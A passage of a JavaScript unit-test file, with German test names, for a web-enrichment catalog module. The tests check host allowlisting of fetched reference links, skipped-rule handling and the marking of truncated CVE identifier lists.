  const rec = [{ external_id: URN, title: 't', summary: '', canonical_url: URL1, evidence: [], attributes: {} }];
  const cat = { key: 'tst-live', visibility: 'public', definition: { enrichment: { enabled: true, execution: { maxRequestsPerRun: 10, maxDepth: 3, maxRunSeconds: 60 }, cache: { enabled: false }, rules: [{ ...RULE, enabled: true }] } } };
  const r = await runEnrichment(cat, rec, { fetchImpl: async () => resp(ARTICLE), resolve: async () => pub(), onProgress: () => { throw new Error('boom'); } });
  assert.equal(r.results[0].status, 'ok');
});

test('reference_url: Seitenrahmen-Links auf nicht erlaubte Hosts verbrauchen die Grenze nicht (F-15); ohne erlaubten Verweis: übersprungen statt fehlgeschlagen', async () => {
  const chrome = Array.from({ length: 6 }, (_v, i) => `<a href="https://cdn${i}.example.net/x">c</a>`).join(' ');
  const page = ARTICLE.replace('<main><article>', `<main>${chrome}<article>`);
  const dep = { ...RULE, id: 'second', name: 'Zweite', dependsOn: ['heise-article'], type: 'reference_url', input: { field: 'references' }, limits: { ...RULE.limits, maxPerRun: 2 }, http: { ...RULE.http, allowedHosts: ['vendor.example'] }, output: { target: 'enrichment.reference', includeProvenance: true, persistRawBody: false } };
  const f = counting((u) => resp(u.startsWith('https://vendor.example') ? '<html><head><title>Advisory 1</title></head><body><main><p>x</p></main></body></html>' : page));
  let r = await runEnrichment(cat([RULE, dep]), [rec()], env(f));
  assert.deepEqual(f.calls, [URL1, 'https://vendor.example/advisory/1'], 'erlaubter Verweis wird trotz vorangehender Fremd-Links abgerufen, Fremd-Hosts nie');
  assert.equal(r.results.find((x) => x.ruleId === 'second').status, 'ok');
  const none = { ...dep, http: { ...dep.http, allowedHosts: ['docs.example'] } };
  r = await runEnrichment(cat([RULE, none]), [rec()], env(counting(() => resp(page))));
  const sk = r.results.find((x) => x.ruleId === 'second'); assert.equal(sk.status, 'skipped'); assert.equal(sk.code, 'no_input');
});

// ---- F-18: gekürzte Kennungslisten werden ausdrücklich als unvollständig gekennzeichnet ----
import { findIdentifiersDetailed, findIdentifiers as findIdsF18, truncationNote as truncNoteF18, extractArticle as extractF18 } from '../src/catalog/enrich/extractors.mjs';
const manyCves = (n) => Array.from({ length: n }, (_, i) => `CVE-2026-${String(10000 + i)}`).join(' ');
test('F-18: Kennungsliste über dem Limit – Gesamtzahl und übernommene Anzahl, Kennzeichnung', () => {
  const r = findIdentifiersDetailed(manyCves(83), ['cve']); assert.equal(r.ids.cve.length, 50); assert.deepEqual(r.truncated.cve, { found: 83, kept: 50 }); assert.equal(truncNoteF18(r.truncated), 'cve 50 von 83');
  const exact = findIdentifiersDetailed(manyCves(50), ['cve']); assert.deepEqual(exact.truncated, {}, 'genau am Limit ist nicht gekürzt'); assert.equal(truncNoteF18(exact.truncated), '');
  assert.equal(findIdsF18(manyCves(83), ['cve']).cve.length, 50, 'bestehende Schnittstelle unverändert'); assert.equal(findIdentifiersDetailed(`${manyCves(60)} ${manyCves(60)}`, ['cve']).truncated.cve.found, 60, 'Duplikate zählen nicht');
});
test('F-18: Seiten-Extraktion markiert Kürzung im Ergebnis und in der Herkunft', () => {
  const html = `<html><head><title>USN</title></head><body><article><p>${manyCves(83)}</p></article></body></html>`;
  const a = extractF18(html, 'https://example.org/usn', {}, 'r1'); assert.equal(a.data.identifiersIncomplete, 'cve 50 von 83'); assert.equal(a.data.identifiersTotal.cve, 83); assert.equal(a.identifiers.cve.length, 50);
  assert.ok(a.provenance.some((p) => p.field === 'identifiersIncomplete'));
  const small = extractF18(`<html><head><title>x</title></head><body><article><p>${manyCves(3)}</p></article></body></html>`, 'https://example.org/u', {}, 'r1'); assert.equal(small.data.identifiersIncomplete, undefined);
});
